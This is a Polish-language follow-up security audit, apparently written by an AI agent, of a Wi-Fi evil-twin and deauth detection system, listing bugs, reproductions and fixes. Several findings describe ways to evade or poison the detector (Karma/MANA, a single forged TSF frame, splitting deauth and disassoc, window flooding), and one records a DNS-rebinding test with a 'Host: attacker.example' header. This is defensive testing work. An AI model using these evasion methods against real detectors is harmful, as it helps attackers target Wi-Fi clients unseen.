# 07 — Ponowny audyt gałęzi `refactor` i polemika z raportami 01–06

**Badany kod:** ten sam commit `4cdcbb8` co w 01–06. Gałąź ma się nazywać `origin/refactor` (zob. §0).
**Cel tej rundy:** (1) krytycznie sprawdzić własne tezy W01–W33 — czy są prawdziwe, czy dobrze ocenione i czy proponowane naprawy są dobre; (2) poszukać błędów, których runda pierwsza nie znalazła.
**Metoda:** ponowne przeczytanie całego kodu Pythona; czterech niezależnych recenzentów (osobne obszary: capture+features, detection+korelacja+ewaluacja, runtime+API+CLI, dashboard+testy). Recenzenci **nie dostali** raportów 01–06, żeby nie powielali moich założeń. Każde ich ustalenie zweryfikowałem sam przed wpisaniem (§3). Reprodukcje zrobiłem programowo, na atrapach (mockach) karty oraz na prawdziwych nagraniach z Alfy z pierwszej rundy. Niczego nie nadawałem i nie zmieniałem kodu aplikacji.
**Statusy:** jak w [01](01-audyt-kodu-i-testow.md). Nowe ustalenia mają numery **N01…**. Polecenia i surowe wyniki: [08](08-dowody-ponownego-audytu.md).

---

## 0. Zmiana nazwy gałęzi — **BLOCKED (poświadczenia)**

- Lokalnie utworzyłem gałąź `refactor` → `4cdcbb8` (bez przełączania `main`, bez zmian w WIP).
- `git push` do `origin` nie przeszedł: w keyringu użytkownika nie ma zapisanych poświadczeń GitHub (`could not read Username for 'https://github.com'`), a sesja była nieinteraktywna. Nie szukałem tokenów na siłę.
- Do wykonania przez autora (najpierw utworzenie nowej gałęzi, dopiero potem usunięcie starej):

  ```bash
  git push origin refactor:refactor
  git ls-remote --heads origin refactor          # sprawdzić: 4cdcbb8b6bc1…
  git push origin --delete claude/thesis-review-implementation-td8t12
  git fetch --prune
  ```

  Jeżeli na GitHubie jest otwarty PR ze starej gałęzi, usunięcie gałęzi go zamknie. Bezpieczniej najpierw zmienić gałąź źródłową PR albo użyć **Settings → Branches → Rename** w GitHubie, który przenosi PR-y automatycznie.

---

## 1. Polemika z własnymi tezami (W01–W33)

| ID | Werdykt po ponownym audycie | Co się zmienia |
|---|---|---|
| W01 | **PODTRZYMANE, naprawa do korekty** | Moja naprawa z 04 §2 („ramki / czas nasłuchu”) jest niepełna. Przy dwell 0,5 s normalizacja zamienia 10 legalnych ramek deauth (np. restart AP) w „20 ramek/s”, czyli w fałszywą burzę. Oprócz szybkości potrzebny jest **minimalny licznik ramek** (np. ≥ 20 w oknie, próg dobrany z rozkładu Poissona dla akceptowanego FPR) i minimalny łączny czas nasłuchu. Bez tego naprawa W01 zamienia fałszywe negatywy na fałszywe pozytywy. |
| W02 | PODTRZYMANE | Ponownie sprawdzone: w nagraniu z hoppingiem (120 s, 7 BSSID) **beacony same w sobie mają 0 skoków** przy maksymalnej przerwie 21,7 s — cały szum pochodzi z probe response. |
| W03 | **PODTRZYMANE i rozszerzone** | Grupowanie po module jest błędne w obie strony. Zawyża wynik, gdy jeden fakt widzą dwa detektory (W03), i zaniża go, gdy jeden detektor widzi kilka niezależnych fizycznie faktów (**N07**). Rodziny cech z 04 §5 naprawiają oba przypadki. |
| W04, W05, W07, W08, W10–W14, W16–W19, W21, W23–W30 | PODTRZYMANE | Kod nie zmienił się między rundami; wnioski i dowody z 01 pozostają ważne. |
| W06 | **PODTRZYMANE, ocena do doprecyzowania** | Wartość „23–25% okien ≥ 5 ppm” dotyczy okien **50 próbek**. Przy pełnym oknie 300 próbek rozrzut to 2,7–2,9 ppm, więc fałszywe `clock_skew_changed` skupiają się w pierwszych minutach po starcie i przy AP słyszanych rzadko (przy hoppingu 50 próbek zbiera się ok. 3 min, 300 — ok. 18 min). Konsekwencja jest jednak poważniejsza, niż pisałem: przez **N01** taki fałszywy sygnał wraz z dowolną burzą deauth daje legalnemu AP `evil_twin`. Do tego dochodzi nowy mechanizm, którego nie opisałem: skok zegara hosta (**N05**). |
| W09 | **PODTRZYMANE, nowy aspekt** | Błąd jest zapisany w ground truth: scenariusz `deauth_storm_only` oczekuje, że **ofiara** dostanie `suspicious` (`evaluation/synthetic.py`, scenariusz 10). Po naprawie W09 ewaluator zgłosi ten scenariusz jako błąd — trzeba poprawić oczekiwania, a nie kod naprawy. |
| W15 | **SKORYGOWANE: P1 → P2** | Przeceniłem ryzyko. `on_hop=tick` wywołuje się po każdym przeskoku (≈0,59 s), więc przy domyślnym dwell zapis i heartbeat działają także na cichych kanałach. Problem istnieje tylko przy długim dwell (np. badanie jednego kanału z `dwell_seconds=60`). |
| W20 | **PODTRZYMANE, poważniejsze** | Nowe dane: od startu systemu (ok. 11 h) **210 odłączeń karty od USB**, w każdej godzinie, mediana odstępu 11 s, także bez żadnego przechwytywania. Po mojej pierwszej rundzie karta wróciła w stanie `DOWN`/`managed` (zostawiłem ją `UP`). Kod nie obsługuje tego zdarzenia — **N03**. |
| W22 | PODTRZYMANE, rozszerzone w N10 | Ten sam mechanizm (porównanie tylko z ostatnim wierszem) przy migoczącym sygnale dopisuje jeden wiersz na każdy zapis. |
| W28 | PODTRZYMANE, rozszerzone | Martwy kod jest też w `Severity.LOW` (nigdzie nie używany) i `ClockSkewEstimator.resets` (liczony, nigdzie nie czytany). |
| W31 | PODTRZYMANE | — |
| W32 | **PODTRZYMANE, poważniejsze** | Ewaluator liczy werdykty w innej semantyce niż sensor (**N06**), więc nawet poprawne scenariusze nie mierzą tego, co robi wdrożony system. |
| W33 | NIEZWERYFIKOWANE (nadal) | Rozstrzygnięcie z istniejących nagrań jest niemożliwe: TSFT **zaczyna się od ok. 0,7 s przy każdym wejściu w tryb monitor** (min. 710 201 µs w dwóch sesjach), a najdłuższa sesja trwała 150 s. Długiego nagrania nie da się teraz zrobić wiarygodnie, bo karta odłącza się średnio co kilkanaście sekund (W20). |

**Sprostowanie do 04 §3 (zegar TSFT):** zapis „każda sesja liczy własne dopasowanie” jest za słaby. TSFT zeruje się także przy każdym ponownym wykryciu karty na USB w trakcie pracy (W20/N03), więc estymator musi dzielić dane na **epoki TSFT** (spadek wartości = nowa epoka). `drift_rx` (TSFT względem zegara hosta) trzeba też liczyć odpornie na skoki zegara hosta (N05) — np. estymatorem Theila–Sena albo z segmentacją po skokach reszt, a nie zwykłym OLS.

**Sprostowanie do 04 §5 (korelacja):** sama zmiana `module → family` nie wystarczy. Trzeba też ograniczyć dołączanie burz (`_linked_storms`) — zob. N01/N02 i §4.

---

## 2. Nowe ustalenia (moje, zweryfikowane)

### A. Wiarygodność werdyktów

#### N01 — Burza deauth w sieci zamienia szum pomiarowy legalnego AP w `evil_twin` · **P0 · POTWIERDZONE**

- **Gdzie:** `src/wiguard/correlation.py:142-155` (`_linked_storms`). Burza z innego BSSID tego samego SSID dołącza się do **każdego** AP, który ma jakikolwiek dowód identity/environment, także słaby dowód dryfu zaufanego profilu.
- **Dowód:** dwa zaufane AP sieci `Corp`, brak bliźniaka. AP-B ma błąd pomiaru skew 6 ppm (zjawisko zmierzone w W06), a burzę deauth sfałszowano z BSSID AP-A. Wynik: **AP-B (legalny) → `evil_twin` 0,865** z wyjaśnieniem „Independent signals agree: this is likely an Evil Twin”. Przy dowodzie MEDIUM (np. skok sekwencji z probe response, W02) wynik to 0,739 → `suspicious`.
- **Skutek:** podczas każdej burzy (ataku albo legalnego masowego rozłączenia) legalne AP sieci z dowolnym szumem dostają najwyższy werdykt. W pracy wyglądałoby to jak trafne wykrycie, a jest fałszywym alarmem.
- **Kierunek:** dołączać burze tylko do AP z dowodem **podszywania** (`unknown_bssid_for_trusted_ssid`, `duplicate_bssid_*`, `security_downgrade`, odstępstwo od większości), nie do dryfu zaufanego profilu. Dodatkowo wymagać nakładania się w czasie (N02).

#### N02 — Burza i nowy AP są łączone bez sprawdzenia, czy działy się w tym samym czasie · **P1 · POTWIERDZONE**

- **Gdzie:** `correlation.py:142-155`, tekst w `correlation.py:212-217` („appeared while clients … were being disconnected”).
- **Dowód:** burza w sekundach 0–30, nowy BSSID zaufanego SSID pojawia się **900 s po jej końcu** → `analyze`: **`evil_twin` 0,865** z twierdzeniem, że AP „pojawił się, gdy klienci byli rozłączani”. W semantyce sensora (okno dowodów 300 s) burza zakończona 230 s wcześniej nadal daje `evil_twin`.
- **Kierunek:** warunek `|episode ∩ [first_seen_AP − Δ, last_seen_AP]| > 0` z jawnym Δ (np. 120 s); tekst wyjaśnienia generowany z faktycznie sprawdzonej relacji czasowej.

#### N05 — Skok zegara hosta (NTP) w oknie daje skew rzędu −1000 ppm przy R² = 1,0 · **P1 · POTWIERDZONE**

- **Gdzie:** `features/frames.py:76` (oś X = `packet.time`, zegar `CLOCK_REALTIME`), `features/clock.py:243-258` (reset tylko przy spadku TSF AP, nie przy skoku czasu hosta).
- **Dowód:** prawdziwy skew 3,0 ppm, okno 300 beaconów, w połowie okna skok zegara hosta: **20 ms → −972,9 ppm (R² = 1,000000)**, 200 ms → −9699 ppm. R² nie odróżnia takiego błędu od dobrego dopasowania.
- **Częstość na badanym hoście:** chrony z `makestep 1 3` przestawia zegar skokowo tylko przy pierwszych 3 aktualizacjach po starcie; potem już tylko płynnie go koryguje (bieżące odchylenie 0,11 ms, korekta częstotliwości 10 ppm). Ryzyko dotyczy więc głównie sensora uruchomionego zaraz po starcie systemu, ręcznej zmiany czasu i hostów z innym demonem czasu. Dlatego P1, nie P0.
- **Kierunek:** oś X z TSFT (04 §3) albo `CLOCK_MONOTONIC`; wykrywanie skoków jako dużych reszt i rozcięcie okna; bramka jakości na resztach, nie na R².

#### N06 — `analyze` i ewaluator działają w innej semantyce niż sensor i `replay` · **P1 · POTWIERDZONE**

- **Gdzie:** `analysis.py:21-35` (bez `now` i bez `evidence_window`), `evaluation/runner.py:35-41` (ewaluacja przez `analyze_pcap`), a `runtime/sensor.py:69` i `runtime/replay.py:35` (okno dowodów 300 s, cykl życia incydentu). Docstring `analysis.py:21`, `cli/commands.py:208` i `README.md:70` twierdzą, że analiza działa „dokładnie tak, jak sensor”.
- **Dowód:** te same ramki (burza w minucie 0, bliźniak od minuty 15, 20 min nagrania): **`analyze`/ewaluator → `evil_twin` 0,865; sensor/`replay` → `suspicious` 0,70.**
- **Skutek:** macierz pomyłek z `fixtures evaluate` nie opisuje zachowania sensora. Rozdział wyników nie może opierać się na `analyze`.
- **Kierunek:** jedna funkcja „przebieg w czasie” (`advance(t)` z W23) używana przez sensor, replay i ewaluator. `analyze` to wtedy po prostu replay bez zapisu. Metryki z osi czasu (TTD), nie z jednego końcowego wywołania `evaluate()`.

#### N07 — Sklonowany BSSID z pięcioma niezależnymi sygnałami nigdy nie przekracza `suspicious` · **P1 · POTWIERDZONE**

- **Gdzie:** `correlation.py:125-133` (maksimum per moduł). Wszystkie sygnały duplikatu i dryfu profilu należą do `IDENTITY`.
- **Dowód:** klon BSSID z innym zegarem (+40 ppm, inny offset), innymi IE, RSSI −25 vs −45 dBm i własnym licznikiem sekwencji → 5 sygnałów (`clock_split`, `ie_split`, `rssi_split`, `sequence_conflict`, `sequence_backward_jump`) → **`suspicious` 0,70**. Ground truth to utrwala: scenariusze `bssid_clone_*` oczekują `suspicious`.
- **Skutek:** atak z klonem BSSID (badanie 04 z `docs/lab`) bez równoczesnego deauth nigdy nie dostaje najwyższego werdyktu, choć ma najsilniejsze fizyczne dowody w całym systemie. To lustrzane odbicie W03.
- **Kierunek:** rodziny cech (04 §5). Przy okazji jawnie uznać, że `ie_split`/`rssi_split` są liczone **pod warunkiem** wykrycia `clock_split`, więc są wzmocnieniem tego dowodu, a nie jego wejściem.

### B. Przechwytywanie i praca ciągła

#### N03 — Po odłączeniu karty od USB sensor przestaje cokolwiek widzieć i raportuje, że działa · **P0 · POTWIERDZONE (mock + log systemu)**

- **Gdzie:** `capture/engine.py:155-169`. Nieudane `set_channel` → `continue` bez pauzy i bez ponownego wejścia w tryb monitor; `on_hop` → `tick` → zapis statusu `mode: live`.
- **Dowód:** (1) atrapa karty zwracająca błąd strojenia: **2,46 mln wywołań `set_channel` w 1 s**, 0 wywołań `sniff`, brak wyjątku. (2) Prawdziwe `iw … set channel` dla nieistniejącego urządzenia: **245 procesów/s** (`No such device (-19)`) — tyle podprocesów na sekundę uruchamiałby sensor. (3) Log jądra: 210 odłączeń karty w 11 h (W20). Karta wraca jako nowe urządzenie w trybie `managed`, więc dalsze `set channel` nadal kończą się błędem. (4) Jeśli odłączenie wypadnie w trakcie `sniff`, wyjątek `OSError` kończy proces — o tym, czy sensor zawiesi się bez danych, czy zakończy, decyduje moment awarii.
- **Skutek:** długi pomiar (FP/h, wielogodzinny baseline) jest bezwartościowy, a dashboard pokazuje „online”.
- **Kierunek:** po K kolejnych błędach albo po zniknięciu `/sys/class/net/<iface>`: stan `degraded`, czekanie z backoffem na powrót interfejsu, ponowne `enter_monitor`, zdarzenie w osi czasu i w metadanych przebiegu (luki w nasłuchu = `ListenInterval` z błędem, 04 §2). Test jednostkowy na atrapie — dokładnie taki jak w 08.

#### N04 — Utrata połączenia Wi-Fi hosta kasuje wynik skanu i ukrywa pierwotny błąd · **P1 · POTWIERDZONE (mock)**

- **Gdzie:** `capture/engine.py:181-189` — `raise AdapterError` w bloku `finally`.
- **Dowód:** pakiety dotarły do potoku, ale `run()` rzucił wyjątek `internal Wi-Fi wlo1 is no longer connected`. W efekcie `wiguard scan` nie wypisuje raportu (`commands.py:123-124`), a `enroll --duration` nie zapisuje profili. Gdy pierwotną przyczyną był `OSError: Network is down`, użytkownik widzi tylko komunikat o Wi-Fi (pierwotny błąd jest wyłącznie w `__context__`).
- **Kierunek:** zwracać ostrzeżenie w `CaptureStats` (np. `internal_lost=True`), a nie rzucać wyjątku w `finally`. Decyzję podejmuje wywołujący (wypisać wynik z adnotacją).

#### N09 — Identyfikatory kontrolowane przez atakującego zwiększają koszt każdej ramki · **P1 · POTWIERDZONE**

- **Gdzie:** `features/disruption.py:140,173` (`Counter` źródeł bez limitu i `sorted(stream.sources)` przy **każdej** ramce), `detection/deauth.py:250`; analogicznie W17 dla BSSID.
- **Dowód:** zalew deauth z losowym adresem źródłowym: **57 µs/ramkę po 5 tys. źródeł → 644 µs/ramkę po 30 tys.**, wzrost liniowy. Przy 1000 ramek/s po ok. 30 s sensor zajmuje ~64% rdzenia i dalej zwalnia, a bufor gniazda zaczyna gubić także beacony.
- **Kierunek:** liczba źródeł jako licznik albo próbka (np. 32 pierwsze + licznik unikalnych), statystyki liczone przy `evaluate`, nie przy każdej ramce; limit liczby śledzonych BSSID z TTL (W17).

### C. Dane, enrollment, dokumentacja

#### N08 — Kolejny `enroll` po cichu kasuje profile innych sieci · **P1 · POTWIERDZONE**

- **Gdzie:** `cli/commands.py:189-195` + `detection/profiles.py:179-184` (zapis całego pliku bez scalania).
- **Dowód:** `enroll --ssid HomeNet` → plik zawiera HomeNet; potem `enroll --ssid CorpNet` → **plik zawiera tylko 3 × CorpNet**. Bliźniak HomeNet (`ssid_clone_new_bssid.pcap`) → **brak alertów**.
- **Kierunek:** scalanie per SSID (zastąp profile tylko enrollowanego SSID), `--replace` dla pełnego nadpisania, wypisanie różnicy.

#### N10 — Brak retencji osi czasu i zdarzeń; migoczący sygnał dopisuje wiersz przy każdym zapisie · **P2 · POTWIERDZONE**

- **Gdzie:** `runtime/writer.py:234-273`; retencję ma tylko `ap_metrics` (`writer.py:226-230`).
- **Dowód:** sygnał zmieniający się co zapis przez 1000 zapisów (83 min) → **1000 wierszy `detection_events` + 1000 wierszy `timeline`**. Przy jednym migoczącym AP to ok. 17 tys. wierszy na dobę w każdej tabeli, a oś czasu w dashboardzie tonie w szumie.
- **Kierunek:** histereza sygnału (np. minimalny czas utrzymania), retencja czasowa tabel. Lokalny WIP na `main` ma już `tests/unit/test_runtime_retention.py` — warto przenieść ten pomysł.

#### N12 — Roadmapa oznacza jako zamknięte punkty, którym kod przeczy · **P1 · POTWIERDZONE-KOD**

- **Gdzie:** `docs/PROJECT-ROADMAP.md:46-53` („P0 — ZAMKNIĘTE 30.10.2026”).
- **Fakty:** „[x] Korelacja: bez podwójnego liczenia, okna czasowe” — zaprzecza temu W03/N07 (liczenie per moduł) i W07 (stan od startu procesu). „[x] README zgodne ze stanem faktycznym” — README podaje sterownik `rtw88_8812au`, a załadowany jest `rtw_8812au` z rodziny rtw88 w wersji DKMS (`lsmod`). README twierdzi też, że replay daje wynik „dokładnie jak live”, czemu przeczy N06.
- **Skutek:** dla komisji to ryzyko wiarygodności: dokument projektu deklaruje właściwości, których system nie ma.
- **Kierunek:** roadmapa jako lista hipotez i testów akceptacyjnych („zamknięte, gdy test X przechodzi”), a nie deklaracji.

### D. Mniejsze

| ID | Prio · status | Gdzie | Ustalenie | Kierunek |
|---|---|---|---|---|
| N11 | **P1** · POTWIERDZONE | `features/disruption.py:133`, `detection/deauth.py:228-231` | Deauth i disassoc to osobne strumienie z osobnymi progami. **9,1 ramki broadcast/s naprzemiennie deauth/disassoc przez 60 s → brak alertu**; te same 9,1/s samego deauth → `suspicious`. Moja pierwsza reprodukcja (9,8/s) trafiła na granicę okna (`≥`, 50 ramek/10 s), dlatego błędnie uznałem ryzyko za małe — korekta po teście recenzenta. | Wspólna szybkość „ramek rozłączających” per BSSID; typ jako szczegół. |
| N13 | P2 · POTWIERDZONE-KOD | `capture/adapter.py:31-33` | `preflight` wymaga istnienia `internal_interface` nawet przy `require_internal_connected: false`. Sensora nie da się uruchomić na hoście bez drugiej karty Wi-Fi (np. Raspberry Pi przez Ethernet). | Sprawdzać interfejs wewnętrzny tylko, gdy jest skonfigurowany. |
| N14 | P2 · POTWIERDZONE-KOD | `detection/events.py:25,35`, `features/clock.py:240` | `Severity.LOW` i `ClockSkewEstimator.resets` — martwy kod (uzupełnienie W28). | Usunąć albo użyć `resets` w dowodzie restartu AP. |
| N15 | P2 · POTWIERDZONE | `README.md:74`, `capture/adapter.py:3` | Opis sterownika (`rtw88_8812au`, „in-kernel”) nie zgadza się z systemem testowym (`rtw_8812au`, `rtw_core`, `rtw_usb` — DKMS). | Opis w `docs/hardware` z `modinfo` i wersją. |
| N16 | P2 · RYZYKO (rozumowanie) | `features/frames.py:108` | Kanał brany jest najpierw z IE (DS/HT Operation), czyli z pola kontrolowanego przez nadawcę; kanał odbioru (RadioTap) jest odrzucany. Na 2,4 GHz to słuszne (przeciek z kanałów sąsiednich), ale traci się tani sygnał „deklarowany ≠ odbierany” na 5 GHz, gdzie przeciek między kanałami 20 MHz jest pomijalny. | Zachować oba kanały; niezgodność na 5 GHz jako sygnał (rodzina `channel`). |
| N17 | **P1** · POTWIERDZONE (program) | `features/sequence.py:128-144` | Kierunek skoku (RFC 1982) liczony jest bez czasu, który upłynął. Po przerwie dłuższej niż ok. 205 s (2048 beaconów przy 10/s) kierunek jest nierozstrzygalny i „skok wstecz” wypada losowo. Test recenzenta: zaufany AP **niesłyszany przez 250 s** (bez restartu) → trwałe `info` 0,42, które 6 h później nadal jest w oknie dowodów. Taka przerwa jest realna przy N03 (odłączenia USB) i AP na skraju zasięgu. Na moich nagraniach z hoppingiem (przerwy ≤ 21,7 s) — 0 przypadków. Wariant z licznikiem wspólnym dla ramek danych (>100 ramek/s, skok przy każdym powrocie na kanał) wykonany tylko programowo; istnienie takiego sprzętu niesprawdzone. | Ignorować kierunek, gdy `Δt · oczekiwana_szybkość > 2048`. |

### E. Sprawdzone i niepotwierdzone (hipotezy odrzucone)

- **Uszkodzone ramki (bad FCS) jako źródło fałszywych BSSID/IE:** 0 ramek z flagą `badFCS` w 25 098 ramkach z dwóch nagrań. Sterownik ich nie przepuszcza, a flaga FCS jest ustawiona, więc Scapy poprawnie obcina sumę kontrolną.
- **Niestabilny fingerprint IE legalnego AP (dynamiczne pola w vendor IE, np. WMM/WPS):** 7 BSSID, po jednym fingerprincie na BSSID w nagraniu 150 s i 120 s. Ryzyko pozostaje dla innych routerów (np. WPS „Selected Registrar” po wciśnięciu przycisku), ale na badanym sprzęcie nie wystąpiło.
- **Ominięcie progów przez rozbicie burzy na deauth i disassoc:** najpierw uznałem je za mało istotne, ale test recenzenta je potwierdził — zob. N11.
- **Fuzzing parsera:** recenzent przepuścił 37 210 obciętych/zmutowanych ramek przez `parse_frame` → `APTracker`/`DisruptionCounter`: 0 wyjątków. Potwierdza to dobrą ocenę parsera z 01 §2.

---

## 3. Ustalenia recenzentów — zweryfikowane

Recenzenci zgłosili łącznie ok. 70 pozycji. Około 30 pokrywa się z W01–W33 albo z N01–N17. To niezależne potwierdzenie (m.in. W01, W02, W04, W05, W07, W08, W11, W12, W14, W17, W18, W21, W24, W25, W26a, N02, N03, N04, N05, N06, N08, N09, N10). Poniżej wyłącznie pozycje **nowe**. Każdą uruchomiłem ponownie albo sprawdziłem w kodzie. Pozycje tylko wywnioskowane są oznaczone jako `RYZYKO`.

### A. Detekcja

| ID | Prio · status | Gdzie | Ustalenie i dowód | Kierunek |
|---|---|---|---|---|
| **N39** | **P1** · POTWIERDZONE | `features/profile.py:329-333` (jeden SSID per BSSID = najczęstszy), `identity.py:226` | **Karma/MANA nie jest wykrywane.** Rogue nadaje beacony `FreeWifi` i odpowiada na sondy o `HomeNet` (40×) → profil `ssid='FreeWifi'` → **brak alertów**. Ukryty rogue odpowiadający na 4 nazwy → wybrana `eduroam` → brak alertów. Przy remisie decyduje porządek alfabetyczny. Najtańszy w praktyce atak na klientów pamiętających sieci. | Zbiór SSID per BSSID; sprawdzenie identity dla każdego ogłaszanego SSID; sygnał „BSSID odpowiada na wiele SSID”. |
| **N41** | **P1** · POTWIERDZONE | `correlation.py:125-133`, `identity.py:243`, `environment.py:104` | **Dodanie nowego, legalnego węzła sieci daje `evil_twin` 0,88.** Nowy BSSID innego modelu tego samego producenta w zapisanej (enrolled) sieci 3 AP → `unknown_bssid_for_trusted_ssid` (identity) + `same_ssid_ie_fingerprint_outlier` (environment). Ten sam fakt („nowy, inny AP”) liczony jako dwa niezależne moduły. Kolejny wariant W03, groźniejszy, bo dotyczy zwykłej rozbudowy sieci. | Rodziny cech (04 §5): obie reguły należą do rodziny „nowy/odstający AP”; `evil_twin` tylko przy dowodzie z innej rodziny fizycznej. |
| **N29** | **P1** · POTWIERDZONE | `features/clock.py:243-247` | **Jedna ramka z niższym TSF zatruwa estymator zegara.** Po spadku TSF okno jest czyszczone, a podejrzana próbka staje się nową kotwicą. Jedna sfałszowana lub uszkodzona ramka, a po niej prawdziwe → skew **134 455,8 ppm** (prawdziwy 12) → HIGH `clock_skew_changed` na zaufanym AP. Atakujący może to zrobić jedną ramką. Odwrotnie: bliźniak z niższym TSF nadający co < 50 beaconów utrzymuje `estimate()=None`, a sprawdzenie zegara w identity jest wtedy po cichu pomijane (`identity.py:273`). | Segment kandydujący: stare dane odrzucać dopiero, gdy nowy zegar utrzyma się przez N próbek; `resets` jako jawny dowód. |
| **N30** | P1 · POTWIERDZONE (program) / RYZYKO (eter) | `features/ie.py:21-24,61-65` | Fingerprint zawiera **pełną treść vendor IE (221)**. (a) Licznik WMM Parameter Set i stan WPS po wciśnięciu przycisku zmieniają hash legalnego AP → możliwe `ie_fingerprint_changed` HIGH. (b) Jeżeli AP tego samego modelu niosą dane urządzenia (WPS UUID-E, nazwa AP w IE Cisco/Aruba), większość w environment nigdy się nie tworzy: test z unikalnym UUID → **otwarty bliźniak sieci WPA2 przechodzi bez alertu**. Na moich nagraniach (7 BSSID) fingerprinty były stabilne, więc (a) i (b) nie są potwierdzone w eterze. | Dla 221: OUI + typ + wybrane stabilne pola; RSN/AKM jako znormalizowana krotka; reguła `security_downgrade` (W10). |
| **N40** | P2 · POTWIERDZONE | `features/frames.py:117-129`, `features/disruption.py:132-145` | Retransmisje deauth (bit Retry) liczone są jako osobne ramki: 12 logicznych rozłączeń → 96 zliczonych → `targeted_unicast_burst` (`info` 0,33) dla legalnego AP. Samo daje tylko `info`, ale sumuje się przez N01/N17. | Pomijać duplikaty (addr2, seq) i ramki z Retry. |
| N43 | P2 · RYZYKO | `detection/duplicate.py:70-72` | Okno duplikatu nie wygasa w czasie. Po odejściu bliźniaka `clock_split` trwa, dopóki jego próbki nie spadną poniżej 8 w oknie 300 — przy hoppingu ok. 20 min otwartego alertu. | Okno czasowe (04 §4). |
| N44 | P2 · RYZYKO | `detection/duplicate.py:70-72,192` | Ominięcie przez zalanie okna: bliźniak nadający ponad ~30× szybciej niż ofiara spycha ją poniżej `min_cluster_samples=8` w oknie 300 próbek, więc `clock_split` i konflikt kanałów nie mają danych. | Okno per (BSSID, klaster/kanał) albo okno czasowe zamiast liczby próbek. |

### B. Cechy i parser

| ID | Prio · status | Gdzie | Ustalenie i dowód | Kierunek |
|---|---|---|---|---|
| N31 | P2 · POTWIERDZONE | `features/ie.py:59-65` | Elementy rozszerzone (ID 255) są rozróżniane tylko po ID. HE Caps+HE Op i EHT Caps+MU-EDCA dają **ten sam hash** → różnice 11ax/11be niewidoczne. | ID `(255, ext_id)`. |
| N32 | P2 · POTWIERDZONE | `features/frames.py:153-157` | `b'Caf\xe9'` i `b'Caf\xe8'` → oba `'Caf�'` (kolizja SSID spoza UTF-8). `b'Net\x00\x00'` ≠ `'Net'` (końcowe NUL nie są obcinane). | Klucz na surowych bajtach (hex), wyświetlanie osobno. |
| N33 | P2 · POTWIERDZONE (program) | `features/frames.py:70-82` | Ramki z flagą `badFCS` są parsowane jako poprawne (interwał 4196 TU zamiast 100). Na żywo sterownik ich nie przepuszcza (0/25 098, §2E), ale w pcapach z innych narzędzi (`fcsfail`) już tak. W połączeniu z N29 — fałszywy alarm zegara. | Odrzucać ramki z `badFCS`. |
| N36 | P2 · POTWIERDZONE | `features/frames.py:117-129` | Ramka zarządzająca z bitem Order (+HTC): Scapy czyta 4 bajty HT Control jako treść — deauth z `reason=7` → `reason=0`; w beaconie przesunęłyby się TSF, interwał i IE. | Pomijać / przesuwać o 4 B, gdy `FCfield & 0x80`. |
| N34 | P2 · POTWIERDZONE | `pipeline.py:176` | `disruption=self.disruption.summaries()` bez `now` — godzinę po burzy raport/JSON nadal pokazuje `rate_per_s=50.0`. | `summaries(now=evaluated_at)`. |
| N35 | P2 · POTWIERDZONE | `config.py:67-100` | Konfiguracja przyjmuje `features.window_size=20 < duplicate_bssid.min_samples=30` (detektor zegara po cichu wyłączony; te same ramki: z domyślnymi → `clock_split`, z 20 → nic) oraz kanały `15, 34, 196` i duplikaty. | Walidator krzyżowy w `WiGuardConfig`; kanały z listy znanych. |
| N37 | P2 · POTWIERDZONE-KOD | `features/frames.py:85-92` | 6 GHz i 4,9 GHz → `channel=None` (beacony 6 GHz nie mają DS/HT Op). Dla RTL8812AU bez znaczenia; dla obcych pcapów — ślepy konflikt kanałów. | Mapowanie 5955–7115 MHz z oznaczeniem pasma. |
| N38 | P2 · POTWIERDZONE (program) | `features/clock.py:247`, `duplicate.py:78` | TSF zamieniany na float przed odjęciem bazy: dla TSF ≥ 2⁶² skew = 0,000 (utrata precyzji). Dotyczy tylko wartości spreparowanych. | Odjąć bazę na liczbach całkowitych. |

### C. Runtime, API, CLI

| ID | Prio · status | Gdzie | Ustalenie i dowód | Kierunek |
|---|---|---|---|---|
| **N18** | **P1** · POTWIERDZONE | `runtime/sensor.py:54-56`, `capture/engine.py:148-152`; Scapy 2.8 `sendrecv.py:1344-1356` | **Wyjątek w callbacku pakietu jest połykany przez Scapy.** `sniff` łapie `Exception` z `prn`, wypisuje `WARNING: Socket … failed`, zamyka gniazdo i kończy dwell. Test: `sniff(offline=…)` z `prn` rzucającym przy 3. pakiecie → „sniff returned normally after 3 packets”. Na żywo dowolny błąd potoku albo zapisu (np. zablokowana baza, pełny dysk w `PcapWriter`) zamienia się w ciche gubienie danych. `replay`/`analyze` na tym samym wejściu kończą się wyjątkiem — tryby zachowują się różnie. | `try/except` w `handle()`, licznik błędów w `CaptureStats`, zapis do bazy poza ścieżką `prn` (flaga → zapis między dwellami). |
| **N19** | **P1** · POTWIERDZONE | `runtime/database.py:35-41` (rollback journal, `timeout=5`), `runtime/sensor.py:50-66` | **Czytelnik trzymający bazę > 5 s zabija sensor.** Test (atrapa przechwytywania): czytelnik trzyma blokadę SHARED 7 s → `[sensor] died after 8.1s: sqlite3.OperationalError: database is locked`. Wystarczy duży eksport CSV, `sqlite3` w terminalu albo DB Browser. Mój test obciążeniowy z 01 §2 (0 błędów) miał krótkie zapytania — wniosek „WAL nie jest potrzebny” jest więc **zbyt mocny** (korekta). | WAL (sprawdzić uprawnienia `-shm` przy root/nie-root), ponowienie zapisu przy następnym ticku zamiast wyjątku, eksport strumieniowy. |
| **N20** | P1 · POTWIERDZONE | `runtime/reader.py:24` (`mode=ro`), `api/app.py` | Po przerwaniu sensora w trakcie transakcji (SIGKILL, OOM, zanik zasilania) zostaje „gorący” `-journal`. Połączenie tylko-do-odczytu nie może go wycofać → **`/api/health`, `/api/sensor`, `/api/alerts` → 500** do czasu otwarcia bazy przez pisarza. | Mapowanie `sqlite3.Error` → 503 z opisem; WAL; procedura w dokumentacji. |
| **N21** | P1 · POTWIERDZONE | `cli/commands.py:224-225`, `runtime/writer.py` | **`wiguard replay` domyślnie pisze do bazy sensora** (`runtime.state_path`) i miesza dane. Test: po replay alert ma `last_seen` 307 dni przed `first_seen`, `/api/sensor` = `replay`, a następny zapis sensora **zamyka bieżący alert** jako „cichy”. | Wymagać `--state-path` dla replay albo odmawiać zapisu do niepustej bazy innego trybu. |
| **N22** | P1 · POTWIERDZONE | `api/app.py:33-35` | Brak kontroli nagłówka `Host` → podatność na DNS rebinding: `Host: attacker.example` → 200. Razem z W24 (WebSocket bez kontroli `Origin`) dowolna strona WWW otwarta przez operatora może czytać dane sensora. | `TrustedHostMiddleware`; kontrola `Origin` w WS (albo usunięcie WS, jak w 05). |
